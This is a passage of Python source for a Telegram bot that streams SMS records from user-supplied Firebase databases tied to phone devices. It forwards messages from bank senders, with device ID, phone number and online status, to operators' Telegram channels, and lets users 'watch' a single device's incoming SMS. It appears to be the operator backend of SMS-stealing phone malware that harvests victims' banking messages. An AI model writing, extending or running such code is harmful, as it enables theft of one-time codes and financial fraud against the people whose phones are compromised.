        safe_phone = html.escape(dev_info.get("phone", "—"))
        online_icon = "🟢 Online" if dev_info.get("online") else "🔴 Offline"

        if not is_bank:
            for uid_str, uu in d["users"].items():
                try: tuid = int(uid_str)
                except: continue
                if fb_url not in uu.get("firebases", []): continue
                if not uu.get("debug"): continue
                text = (
                    f"❌ <b>REJECTED</b> ({html.escape(reason)})\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_CLOCK, '🕐')} <b>Time</b> : {ts_str}\n"
                    f"{e(E_PHONE, '📱')} <b>Device</b> : <code>{safe_dev}</code>\n"
                    f"{e(E_CALL, '📞')} <b>Number</b> : <code>{safe_phone}</code>\n"
                    f"{e(E_GLOBE, '🌐')} <b>Firebase</b> : <code>{safe_fb}</code>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_BANK, '🏦')} <b>Sender ID</b> : <code>{safe_sid}</code>\n"
                    f"{e(E_CALL, '📞')} <b>Sender</b> : <code>{safe_snum}</code>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_BOLT, '⚡')} <b>SMS</b> :\n<code>{safe_body}</code>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>"
                )
                for ch in uu.get("channels", []):
                    if isinstance(ch, dict) and ch.get("id"):
                        await throttled_send(bot, ch["id"], "send_message", text, parse_mode="HTML")
                uu["stats"]["rejected"] = uu["stats"].get("rejected", 0) + 1
            continue

        body_escaped, has_emoji = replace_emojis_body(body)
        body_render = f"<blockquote>{body_escaped}</blockquote>" if has_emoji else f"<code>{body_escaped}</code>"

        watch_hash = hashlib.md5(f"{fb_url}|{dev_id}".encode()).hexdigest()[:16]
        wh_data = d.setdefault("watch_hashes", {})
        if watch_hash not in wh_data:
            wh_data[watch_hash] = {"fb_url": fb_url, "dev_id": dev_id, "ts": now_ts}

        text = (
            f"{e(E_MONEY, '💰')} <b>BANK TRANSACTION</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_CLOCK, '🕐')} <b>Time</b> : {ts_str}\n"
            f"{e(E_PHONE, '📱')} <b>Device</b> : <code>{safe_dev}</code>\n"
            f"{e(E_CALL, '📞')} <b>Number</b> : <code>{safe_phone}</code>\n"
            f"{e(E_BOLT, '⚡')} <b>Status</b> : {online_icon}\n"
            f"{e(E_GLOBE, '🌐')} <b>Firebase</b> : <code>{safe_fb}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_BANK, '🏦')} <b>Sender ID</b> : <code>{safe_sid}</code>\n"
            f"{e(E_CALL, '📞')} <b>Sender</b> : <code>{safe_snum}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_BOLT, '⚡')} <b>SMS</b> :\n{body_render}\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{collapse_footer()}"
        )

        kb = None
        if _BOT_USERNAME:
            watch_url = f"https://t.me/{_BOT_USERNAME}?start=watch_{watch_hash}"
            kb = InlineKeyboardMarkup(inline_keyboard=[[
                InlineKeyboardButton(text="📩 Show new messages", url=watch_url)
            ]])

        target_channels = {}
        for uid_str, uu in d["users"].items():
            if fb_url in uu.get("firebases", []):
                for ch in uu.get("channels", []):
                    if isinstance(ch, dict) and ch.get("id"):
                        target_channels[ch["id"]] = ch
        supervisor_ids = {OWNER_ID, ADMIN_ID} | set(d.get("admins", []))
        for sid in supervisor_ids:
            sid_u = usr(sid, d)
            for ch in sid_u.get("channels", []):
                if isinstance(ch, dict) and ch.get("id"):
                    cid = ch["id"]
                    if cid not in target_channels:
                        target_channels[cid] = ch

        diag(f"FANOUT {len(target_channels)} channels")

        for ch_id in target_channels:
            await throttled_send(bot, ch_id, "send_message", text,
                                 parse_mode="HTML", reply_markup=kb)

        for uid_str, uu in d["users"].items():
            for wh, wd in uu.get("watching", {}).items():
                if wd.get("fb_url") == fb_url and wd.get("dev_id") == dev_id:
                    await throttled_send(bot, int(uid_str), "send_message",
                                         text, parse_mode="HTML", reply_markup=kb)
                    break

        today = datetime.now().strftime("%Y-%m-%d")
        for uid_str, uu in d["users"].items():
            if fb_url in uu.get("firebases", []):
                uu["stats"]["sent"] = uu["stats"].get("sent", 0) + 1
                if uu["stats"].get("date") != today:
                    uu["stats"]["date"] = today; uu["stats"]["today"] = 0
                uu["stats"]["today"] += 1

    if changed: save(d)

def ensure_stream(bot, uid, fb_url, session):
    d = load()
    if fb_url in d.get("dead_firebases", []): return
    key = (uid, fb_url)
    t = _stream_tasks.get(key)
    if t and not t.done(): return
    _stream_tasks[key] = asyncio.create_task(fb_stream_worker(bot, uid, fb_url, session))

def stop_stream(uid, fb_url):
    t = _stream_tasks.pop((uid, fb_url), None)
    if t and not t.done(): t.cancel()

def stop_all_streams():
    for key, task in list(_stream_tasks.items()):
        if not task.done():
            task.cancel()
    _stream_tasks.clear()

def restart_all_streams(bot):
    stop_all_streams()
    d = load()
    session = get_session()
    dead = set(d.get("dead_firebases", []))
    started = 0
    for uid_str, uu in d.get("users", {}).items():
        try: uid = int(uid_str)
        except Exception: continue
        for fb_url in uu.get("firebases", []):
            if fb_url in dead: continue
            ensure_stream(bot, uid, fb_url, session)
            started += 1
    return started

# ══════════════════════════════════════════════
#  STATES
# ══════════════════════════════════════════════
class S(StatesGroup):
    fb_input = State()
    ch_input = State()
    broadcast_msg = State()
    bcast_target = State()
    restore_file = State()
    rmfb_number = State()   # NEW — delete firebase by number

KNOWN_BUTTONS = {
    "🔥 Add Firebase", "📡 Add Channel",
    "📋 My Firebase", "📺 My Channels",
    "📊 Status", "❓ Help",
    "📢 Broadcast", "⚙️ Bot ON/OFF",
    "❌ Cancel",
}

# ══════════════════════════════════════════════
#  KEYBOARDS
# ══════════════════════════════════════════════
def kb_main(uid, d):
    kb = [
        [KeyboardButton(text="🔥 Add Firebase"), KeyboardButton(text="📡 Add Channel")],
        [KeyboardButton(text="📋 My Firebase"), KeyboardButton(text="📺 My Channels")],
        [KeyboardButton(text="📊 Status"), KeyboardButton(text="❓ Help")],
    ]
    if is_admin(uid, d):
        kb.append([KeyboardButton(text="📢 Broadcast"), KeyboardButton(text="⚙️ Bot ON/OFF")])
    return ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)

def kb_cancel():
    return ReplyKeyboardMarkup(keyboard=[[KeyboardButton(text="❌ Cancel")]], resize_keyboard=True)

def kb_fb_controls():
    """Two inline buttons: delete by number + clear all. Blue in Telegram."""
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔢 Delete by number", callback_data="rmfb:ask_number")],
        [InlineKeyboardButton(text="🗑 Clear ALL Firebases", callback_data="rmfb:clear_all")],
    ])

def kb_rm_channels_range(u, start, end):
    rows = []
    for i in range(start, min(end, len(u["channels"]))):
        c = u["channels"][i]
        rows.append([InlineKeyboardButton(text=f"🗑 {i+1}. {c['title'][:40]}",
                                          callback_data=f"rm_ch:{i}")])
    return InlineKeyboardMarkup(inline_keyboard=rows) if rows else None

def kb_admin():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="👥 Users", callback_data="adm:users"),
         InlineKeyboardButton(text="📊 Stats", callback_data="adm:stats")],
        [InlineKeyboardButton(text="📢 Broadcast", callback_data="adm:bcast")],
        [InlineKeyboardButton(text="📦 Backup File", callback_data="adm:backup"),
         InlineKeyboardButton(text="♻️ Restore", callback_data="adm:restore")],
        [InlineKeyboardButton(text="🔍 Dead Firebase", callback_data="adm:dead")],
    ])

def kb_bcast_target():
    return ReplyKeyboardMarkup(
        keyboard=[
            [KeyboardButton(text="👤 Users")],
            [KeyboardButton(text="📺 Channels")],
            [KeyboardButton(text="🌐 Both")],
            [KeyboardButton(text="❌ Cancel")],
        ], resize_keyboard=True)

def kb_add_channel(cid, ctitle):
    short_title = ctitle[:25] if ctitle else str(cid)
    return InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text=f"✅ Add {short_title}", callback_data=f"addch:{cid}")
    ]])

# ══════════════════════════════════════════════
#  FORCE JOIN  (pending counts as joined)
# ══════════════════════════════════════════════
async def check_joined(bot, uid):
    if uid in load().get("admins", []): return True
    try:
        m = await bot.get_chat_member(FORCE_CH_ID, uid)
        return m.status in ("creator", "administrator", "member", "restricted", "pending")
    except Exception: return False

async def resolve_chat(bot, text):
    text = text.strip()
    try:
        if text.lstrip("-").isdigit():
            c = await bot.get_chat(int(text))
            return c.id, c.title or str(c.id), None
        if "t.me/" in text or "telegram.me/" in text:
            if "+" in text or "joinchat/" in text:
                return None, None, "private_invite"
            slug = re.split(r"t(?:elegram)?\.me/", text, maxsplit=1)[-1].split("/")[0].split("?")[0]
            if not slug: return None, None, "bad_link"
            c = await bot.get_chat(f"@{slug}")
            return c.id, c.title or str(c.id), None
        if not text.startswith("@"): text = f"@{text}"
        c = await bot.get_chat(text)
        return c.id, c.title or str(c.id), None
    except Exception as ex:
        err_str = str(ex).lower()
        if "chat not found" in err_str: return None, None, "not_found"
        if "bot is not a member" in err_str or "not enough rights" in err_str or "chat_write_forbidden" in err_str:
            return None, None, "not_admin"
        log.warning(f"resolve_chat err: {ex}")
        return None, None, f"error: {err_str[:60]}"

# ══════════════════════════════════════════════
#  BROADCAST
# ══════════════════════════════════════════════
async def do_broadcast(bot, uid, msg, target):
    d = load()
    if not is_admin(uid, d): return
    user_ids = [int(k) for k in d["users"].keys()]
    channel_ids = []
    seen_ch = set()
    for uu in d["users"].values():
        for c in uu.get("channels", []):
            cid = c.get("id")
            if cid and cid not in seen_ch: seen_ch.add(cid); channel_ids.append(cid)
    if target == "users": targets = user_ids
    elif target == "channels": targets = channel_ids
    else: targets = user_ids + channel_ids
    sent = fail = 0
    BCAST_DELAY = 0.05
    for tid in targets:
        for _attempt in range(3):
            try:
                await msg.copy_to(tid); sent += 1
                break
            except TelegramRetryAfter as ex:
                if _attempt == 2:
                    fail += 1; break
                log.warning(f"[BCAST] flood {ex.retry_after}s chat={tid}")
                await asyncio.sleep(ex.retry_after + 1)
            except Exception:
                fail += 1
                break
        await asyncio.sleep(BCAST_DELAY)
    await throttled_send(bot, uid, "send_message",
        f"{e(E_GREEN_CHECK, '✅')} <b>BROADCAST DONE</b>\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"✅ <b>Sent</b> : {sent}\n"
        f"❌ <b>Failed</b> : {fail}\n"
        f"🎯 <b>Target</b> : {target}\n"
        f"💎 <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>",
        parse_mode="HTML")

# ══════════════════════════════════════════════
#  ROUTER + CALLBACKS
# ══════════════════════════════════════════════
R = Router()

@R.callback_query()
async def cb_handler(cb: CallbackQuery, bot: Bot, state: FSMContext):
    if cb.from_user is None: return
    uid = cb.from_user.id
    data = cb.data or ""
    d = load(); u = usr(uid, d)
    try:
        if data.startswith("unwatch:"):
            wh = data[8:]
            if wh in u.get("watching", {}):
                del u["watching"][wh]; save(d)
                await cb.answer("✅ Stopped")
                try: await cb.message.edit_text("⏹ <b>Stopped watching.</b>", parse_mode="HTML")
                except Exception: pass
            else: await cb.answer("Not watching")
            return

        if data.startswith("addch:"):
            try: cid = int(data[6:])
            except Exception: await cb.answer("Invalid"); return
            if any(c["id"] == cid for c in u["channels"]):
                await cb.answer("Already added"); return
            ctitle = str(cid)
            try:
                c = await bot.get_chat(cid)
                ctitle = c.title or ctitle
            except Exception: pass
            u["channels"].append({"id": cid, "title": ctitle})
            save(d)
            await cb.answer("✅ Added!")
            has_fb = bool(u.get("firebases"))
            forward_note = ("🟢 Bank transactions will be forwarded here."
                            if has_fb else
                            "🟢 Bank transactions will be forwarded here once you add a Firebase.")
            try:
                await cb.message.edit_text(
                    f"{e(E_GREEN_CHECK, '✅')} <b>CHANNEL ADDED</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_TV, '📺')} <b>Title</b> : {html.escape(ctitle)}\n"
                    f"🆔 <b>ID</b> : <code>{cid}</code>\n" + forward_note,
                    parse_mode="HTML")
            except Exception: pass
            return

        # ─── DELETE BY NUMBER (ask) ───
        if data == "rmfb:ask_number":
            await cb.answer()
            if not u["firebases"]:
                try: await cb.message.edit_text("📭 No Firebase to delete.", parse_mode="HTML")
                except Exception: pass
                return
            await state.set_state(S.rmfb_number)
            await cb.message.answer(
                "🔢 <b>DELETE FIREBASE BY NUMBER</b>\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                f"📦 <b>Total</b> : {len(u['firebases'])}\n\n"
                "Send the number of the firebase you want to delete.\n"
                "Example: <code>38</code>\n\n"
                "Send /cancel to abort.",
                parse_mode="HTML", reply_markup=kb_cancel())
            return

        # ─── CLEAR ALL (confirm) ───
        if data == "rmfb:clear_all":
            await cb.answer()
            count = len(u["firebases"])
            if count == 0:
                try: await cb.message.edit_text("📭 No Firebase to clear.", parse_mode="HTML")
                except Exception: pass
                return
            confirm_kb = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="✅ Yes, delete ALL", callback_data="rmfb:confirm_clear")],
                [InlineKeyboardButton(text="❌ Cancel", callback_data="rmfb:cancel_clear")],
            ])
            try:
                await cb.message.edit_text(
                    f"⚠️ <b>CONFIRM DELETE ALL</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"🔥 <b>Firebases to delete</b> : {count}\n\n"
                    "<i>This will stop all streams for these firebases.\n"
                    "Channel connections are preserved.</i>\n\n"
                    "Are you sure?",
                    parse_mode="HTML", reply_markup=confirm_kb)
            except Exception: pass
            return

        if data == "rmfb:confirm_clear":
            await cb.answer("Clearing...")
            count = len(u["firebases"])
            for fb in list(u["firebases"]):
                stop_stream(uid, fb)
            u["firebases"] = []
            save(d)
            try:
                await cb.message.edit_text(
                    f"✅ <b>Cleared {count} firebase(s)</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    "All streams stopped.\n"
                    "Channels preserved.",
                    parse_mode="HTML")
            except Exception: pass
            return

        if data == "rmfb:cancel_clear":
            await cb.answer("Cancelled")
            try: await cb.message.edit_text("❌ Cancelled.", parse_mode="HTML")
            except Exception: pass
            return

        # ─── legacy per-item remove ───
        if data.startswith("rm_fb:"):
            try: idx = int(data[6:])
            except Exception: await cb.answer("Invalid button"); return
            if 0 <= idx < len(u["firebases"]):
                url = u["firebases"].pop(idx)
                stop_stream(uid, url); save(d)
                await cb.answer("✅ Removed")
                try:
                    await cb.message.edit_text(
                        f"✅ <b>Removed</b>\n\n"
                        f"🌐 <code>{html.escape(url)}</code>\n\n"
                        f"📦 <b>Remaining</b> : {len(u['firebases'])}",
                        parse_mode="HTML")
                except Exception: pass
            else: await cb.answer("Already removed")
            return

        if data.startswith("rm_ch:"):
            try: idx = int(data[6:])
            except Exception: await cb.answer("Invalid button"); return
            if 0 <= idx < len(u["channels"]):
                ch = u["channels"].pop(idx); save(d)
                await cb.answer("✅ Removed")
                try:
                    if u["channels"]:
                        total = len(u["channels"])
                        show_count = min(15, total)
                        lines = [f"{i+1}. <b>{html.escape(c['title'])}</b>\n   <code>{c['id']}</code>"
                                 for i, c in enumerate(u["channels"][:show_count])]
                        note = ""
                        if total > show_count:
                            note = (f"\n━━━━━━━━━━━━━━━━━━━\nℹ️ Showing first {show_count} of {total}\n")
                        else:
                            note = "\n━━━━━━━━━━━━━━━━━━━\n"
                        await cb.message.edit_text(
                            f"{e(E_TV, '📺')} <b>MY CHANNELS ({total})</b>\n"
                            "━━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines) + note + "🗑 Tap below to remove:",
                            parse_mode="HTML", reply_markup=kb_rm_channels_range(u, 0, show_count))
                    else:
                        await cb.message.edit_text(
                            f"📭 No channel left.\nRemoved: {html.escape(ch['title'])}",
                            parse_mode="HTML")
                except Exception: pass
            else: await cb.answer("Already removed")
            return

        if data == "adm:users":
            if not is_admin(uid, d): await cb.answer("Denied", show_alert=True); return
            lines = []
            for uid_str, uu in list(d["users"].items())[:30]:
                uname = uu.get("username") or uid_str
                lines.append(f"• @{uname} — {len(uu.get('firebases',[]))} fb, {len(uu.get('channels',[]))} ch")
            if not lines: lines = ["(no users)"]
            try:
                await cb.message.edit_text(f"👥 <b>USERS ({len(d['users'])})</b>\n\n" + "\n".join(lines), parse_mode="HTML")
            except Exception: pass
            await cb.answer(); return

        if data == "adm:stats":
            if not is_admin(uid, d): await cb.answer("Denied", show_alert=True); return
            total_fb = sum(len(uu.get("firebases", [])) for uu in d["users"].values())
            total_ch = sum(len(uu.get("channels", [])) for uu in d["users"].values())
            total_sent = sum(uu.get("stats", {}).get("sent", 0) for uu in d["users"].values())
            watching_count = sum(len(uu.get("watching", {})) for uu in d["users"].values())
            dead_count = len(d.get("dead_firebases", []))
            try:
                await cb.message.edit_text(
                    f"📊 <b>GLOBAL STATS</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"👥 Users : {len(d['users'])}\n"
                    f"🔥 Firebases : {total_fb}\n"
                    f"💀 Dead : {dead_count}\n"
                    f"📺 Channels : {total_ch}\n"
                    f"💬 Sent : {total_sent}\n"
                    f"👀 Watching : {watching_count}\n"
                    f"⚡ Streams : {len(_stream_tasks)}\n"
                    f"🏦 Learned senders : {len(d.get('dynamic_senders', []))}",
                    parse_mode="HTML")
            except Exception: pass
            await cb.answer(); return

        if data == "adm:bcast":
            if not is_admin(uid, d): await cb.answer("Denied", show_alert=True); return
            await cb.answer()
            try: await cb.message.answer("📢 Use Broadcast button in main menu.")
            except Exception: pass
            return

        if data == "adm:backup":
            if not is_admin(uid, d): await cb.answer("Denied", show_alert=True); return
            await cb.answer("📦 Sending backup...")
            try:
                prune_caches(d)
                ts = datetime.now().strftime("%Y%m%d_%H%M%S")
                with open(DATA_FILE, "w") as f: json.dump(d, f, indent=2)
                await cb.message.answer_document(
                    FSInputFile(DATA_FILE, filename=f"backup_{ts}.json"),
                    caption=(f"📦 <b>Backup File</b>\n"
                             f"🕐 {datetime.now().strftime('%d/%m/%Y %H:%M')}\n"
                             f"👥 Users: {len(d['users'])}\n"
                             f"🔥 Firebases: {sum(len(uu.get('firebases',[])) for uu in d['users'].values())}\n"
                             f"📦 Size: {os.path.getsize(DATA_FILE)} bytes\n\n"
                             f"<i>Save this file. If bot crashes, upload it to restore.</i>\n"
                             f"💎 <b>{BOT_NAME}</b>"),
                    parse_mode="HTML")
            except Exception as ex:
                await cb.message.answer(f"❌ Backup failed: {ex}")
            return

        if data == "adm:restore":
            if not is_admin(uid, d): await cb.answer("Denied", show_alert=True); return
            await state.set_state(S.restore_file)
            await cb.answer()
            await cb.message.answer(
                "♻️ <b>RESTORE DATA</b>\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                "Upload a backup <code>.json</code> file now (max 50MB).\n\n"
                "⚠️ <b>Will REPLACE all current data:</b>\n"
                "• Users, firebases, channels\n"
                "• Admins, banned, dynamic senders\n"
                "• Watch states, stats\n\n"
                "🔄 <b>Streams will auto-restart</b> after restore.\n"
                "Dead firebases will be cleared for fresh retry.\n\n"
                "Send /cancel to abort.",
                parse_mode="HTML")
            return

        if data == "adm:dead":
            if not is_admin(uid, d): await cb.answer("Denied", show_alert=True); return
            dead = d.get("dead_firebases", [])
            if not dead:
                await cb.answer("No dead firebases"); return
            lines = [f"• <code>{html.escape(u_)}</code>" for u_ in dead[:20]]
            total_dead = len(dead)
            note = f"\n... and {total_dead - 20} more" if total_dead > 20 else ""
            kb_clear = InlineKeyboardMarkup(inline_keyboard=[[
                InlineKeyboardButton(text="🗑 Clear all dead", callback_data="adm:clear_dead")
            ]])
            try:
                await cb.message.edit_text(
                    f"💀 <b>DEAD FIREBASES ({total_dead})</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    + "\n".join(lines) + note +
                    "\n━━━━━━━━━━━━━━━━━━━\n"
                    "<i>These returned 401/402/403/404. Streams stopped.</i>",
                    parse_mode="HTML", reply_markup=kb_clear)
            except Exception: pass
            await cb.answer(); return

        if data == "adm:clear_dead":
            if not is_admin(uid, d): await cb.answer("Denied", show_alert=True); return
            count = len(d.get("dead_firebases", []))
            d["dead_firebases"] = []; save(d)
            await cb.answer(f"Cleared {count}")
            try: await cb.message.edit_text(f"✅ Cleared {count} dead firebases. Restart to retry them.", parse_mode="HTML")
            except Exception: pass
            return

        await cb.answer("⚠️ Unknown button — try again")
    except Exception as ex:
        log.warning(f"cb_handler err: {ex}")
        try: await cb.answer("⚠️ Error")
        except Exception: pass

# ══════════════════════════════════════════════
#  /start
# ══════════════════════════════════════════════
@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    await state.clear()
    uid = msg.from_user.id; d = load()
    text = msg.text or ""
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned."); return
    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is currently OFF. Contact admin."); return
    if not await check_joined(bot, uid):
        await msg.answer(
            "🔒 <b>ACCESS DENIED</b>\n\n"
            "Join our private channel first:\n"
            f"👉 {FORCE_CH_LINK}\n\n"
            "<i>Send join request — bot will count it as joined.\n"
            "Then /start again.</i>",
            parse_mode="HTML")
        return
    u = usr(uid, d); u["username"] = msg.from_user.username or ""

    today = datetime.now().strftime("%Y-%m-%d")
    if u["stats"].get("date") != today:
        u["stats"]["date"] = today
        u["stats"]["today"] = 0

    parts = text.split()
    if len(parts) >= 2 and parts[1].startswith("watch_"):
        wh = parts[1][6:]
        wh_data = d.get("watch_hashes", {}).get(wh)
        if not wh_data:
            await msg.answer("❌ <b>Invalid or expired watch link.</b>", parse_mode="HTML"); return
        fb_url = wh_data["fb_url"]; dev_id = wh_data["dev_id"]
        if fb_url not in u.get("firebases", []):
            await msg.answer("❌ <b>No access to this device.</b>\n\nAdd Firebase first:\n"
                             f"<code>{html.escape(fb_url)}</code>", parse_mode="HTML"); return
        if wh in u.get("watching", {}):
            await msg.answer("👀 You're already watching this device."); return
        u.setdefault("watching", {})[wh] = {"fb_url": fb_url, "dev_id": dev_id, "ts": time.time()}
        save(d)
        kb = InlineKeyboardMarkup(inline_keyboard=[[
            InlineKeyboardButton(text="⏹ Stop Watching", callback_data=f"unwatch:{wh}")
        ]])
        await msg.answer(
            f"👀 <b>Now Watching Device</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_PHONE, '📱')} <b>Device</b> : <code>{html.escape(dev_id)}</code>\n"
            f"{e(E_GLOBE, '🌐')} <b>Firebase</b> : <code>{html.escape(fb_url)}</code>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "📩 All new SMS from this device will be sent here.",
            parse_mode="HTML", reply_markup=kb)
        return

    save(d)
    await msg.answer(
        f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME}</b>\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>User</b> : @{msg.from_user.username or uid}\n"
        f"{e(E_FIRE, '🔥')} <b>Firebase</b> : {len(u['firebases'])}\n"
        f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
        f"👀 <b>Watching</b> : {len(u.get('watching', {}))}\n"
        "━━━━━━━━━━━━━━━━━━━\n" + collapse_footer(),
        parse_mode="HTML", reply_markup=kb_main(uid, d))

@R.message(Command("cancel"))
async def cmd_cancel(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    await state.clear()
    await msg.answer("Cancelled.", reply_markup=kb_main(msg.from_user.id, load()))

@R.message(S.broadcast_msg)
async def bcast_any(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    uid = msg.from_user.id; d = load()
    if not is_admin(uid, d):
        await state.clear(); await msg.answer("🚫 Admin only."); return
    _cancel_text = (msg.text or msg.caption or "").strip()
    if _cancel_text == "❌ Cancel":
        await state.clear(); await msg.answer("Cancelled.", reply_markup=kb_main(uid, d)); return
    if msg.text:
        t = msg.text.strip()
        if t in KNOWN_BUTTONS or t.startswith("/"):
            await state.clear(); await txt(msg, state, bot); return
    data = await state.get_data(); target = data.get("bcast_target", "both")
    await state.clear()
    await do_broadcast(bot, uid, msg, target)
    await msg.answer("✅ Broadcast finished.", reply_markup=kb_main(uid, d))

# ══════════════════════════════════════════════
#  DELETE FIREBASE BY NUMBER (state handler)
# ══════════════════════════════════════════════
@R.message(S.rmfb_number, F.text)
async def handle_rmfb_number(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    uid = msg.from_user.id; d = load(); u = usr(uid, d)
    text = msg.text.strip()
    if text in ("❌ Cancel", "/cancel"):
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, d))
        return
    if not text.isdigit():
        await msg.answer("❌ Send a number. Example: <code>38</code>\nOr /cancel.",
                         parse_mode="HTML", reply_markup=kb_cancel())
        return
    idx = int(text) - 1
    if 0 <= idx < len(u["firebases"]):
        url = u["firebases"].pop(idx)
        stop_stream(uid, url)
        save(d)
        await state.clear()
        await msg.answer(
            f"✅ <b>Firebase #{text} deleted</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <code>{html.escape(url)}</code>\n\n"
            f"📦 <b>Remaining</b> : {len(u['firebases'])}",
            parse_mode="HTML", reply_markup=kb_main(uid, d))
    else:
        await msg.answer(
            f"❌ <b>Invalid number</b>\n"
            f"Range: <code>1 - {len(u['firebases'])}</code>\n\n"
            f"Try again or /cancel.",
            parse_mode="HTML", reply_markup=kb_cancel())

# ══════════════════════════════════════════════
#  DOCUMENT HANDLER (restore)
# ══════════════════════════════════════════════
MAX_RESTORE_BYTES = 50 * 1024 * 1024

@R.message(S.restore_file, F.document)
async def handle_restore_doc(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    uid = msg.from_user.id; d = load()
    if not is_admin(uid, d): await state.clear(); return
    if msg.document.file_size and msg.document.file_size > MAX_RESTORE_BYTES:
        await msg.answer("❌ File too big (max 50MB).")
        await state.clear(); return
    try:
        file = await bot.get_file(msg.document.file_id)
        raw = await bot.download_file(file.file_path)
        if hasattr(raw, "read"):
            raw = raw.read()
        new_data = json.loads(raw)
        if not isinstance(new_data, dict) or "users" not in new_data:
            await msg.answer("❌ <b>Invalid backup file</b> — not a valid bot data JSON.",
                             reply_markup=kb_main(uid, d))
            await state.clear(); return
        global _DATA
        _DATA = new_data
        for k, v in _DEF.items(): _DATA.setdefault(k, deepcopy(v))
        for a in (OWNER_ID, ADMIN_ID):
            if a not in _DATA["admins"]: _DATA["admins"].append(a)

        # ─── FIX: clear dedup + dead lists + normalize URLs, then restart streams ───
        _DATA["global_dedup"] = {}                # fresh fingerprints
        _DATA["dead_firebases"] = []              # retry all firebases
        # Normalize every firebase URL
        for uid_str, uu in _DATA.get("users", {}).items():
            if isinstance(uu.get("firebases"), list):
                fixed = []
                seen = set()
                for fb in uu["firebases"]:
                    nfb = norm_fb(fb)
                    if nfb and nfb not in seen:
                        seen.add(nfb)
                        fixed.append(nfb)
                uu["firebases"] = fixed

        with open(DATA_FILE, "w") as f: json.dump(_DATA, f, indent=2)
        await state.clear()

        # ─── FIX: restart all streams ───
        started = restart_all_streams(bot)
        log.info(f"♻️ Restore: {started} streams restarted")

        await msg.answer(
            f"{e(E_GREEN_CHECK, '✅')} <b>DATA RESTORED!</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"👥 Users: {len(_DATA.get('users', {}))}\n"
            f"🔥 Firebases: {sum(len(uu.get('firebases',[])) for uu in _DATA.get('users',{}).values())}\n"
            f"📺 Channels: {sum(len(uu.get('channels',[])) for uu in _DATA.get('users',{}).values())}\n"
            f"🏦 Learned: {len(_DATA.get('dynamic_senders', []))}\n"
            f"⚡ Streams started: <b>{started}</b>\n"
            f"💀 Dead list: <b>cleared</b>\n"
            f"🔄 Dedup: <b>cleared</b>\n\n"
            "<i>Bot ready. Send /status to confirm.</i>",
            parse_mode="HTML", reply_markup=kb_main(uid, _DATA))
    except json.JSONDecodeError as jex:
        await msg.answer(f"❌ <b>Invalid JSON:</b> <code>{jex}</code>", parse_mode="HTML")
        await state.clear()
    except Exception as ex:
        await msg.answer(f"❌ <b>Restore failed:</b> <code>{ex}</code>", parse_mode="HTML")
        await state.clear()

@R.message(S.restore_file, F.text)
async def handle_restore_text(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    uid = msg.from_user.id
    if msg.text and msg.text.strip() in ("❌ Cancel", "/cancel"):
        await state.clear()
        await msg.answer("Cancelled.", reply_markup=kb_main(uid, load()))
        return
    await msg.answer("📎 Please upload a .json file, or /cancel.")

@R.message(S.restore_file, F.photo | F.video | F.audio | F.voice | F.sticker)
async def handle_restore_media(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    await msg.answer("📎 Please upload a .json document, or /cancel.")

# ══════════════════════════════════════════════
#  TEXT HANDLER
# ══════════════════════════════════════════════
@R.message(F.text)
async def txt(msg: Message, state: FSMContext, bot: Bot):
    if msg.from_user is None: return
    uid = msg.from_user.id; text = msg.text.strip()
    d = load(); u = usr(uid, d); st = await state.get_state()
    if not d.get("bot_on", True) and not is_admin(uid, d):
        await msg.answer("🔴 Bot is OFF."); return
    if uid in d.get("banned", []):
        await msg.answer("🚫 You are banned."); return
    if not is_admin(uid, d) and not await check_joined(bot, uid):
        await msg.answer(f"🔒 Join channel first: {FORCE_CH_LINK}"); return

    fwd = getattr(msg, "forward_origin", None)
    if fwd and isinstance(fwd, MessageOriginChannel):
        cid = fwd.chat.id
        ctitle = fwd.chat.title or str(cid)
        is_admin_in_ch = False
        try:
            bot_id = (await bot.get_me()).id
            bm = await bot.get_chat_member(cid, bot_id)
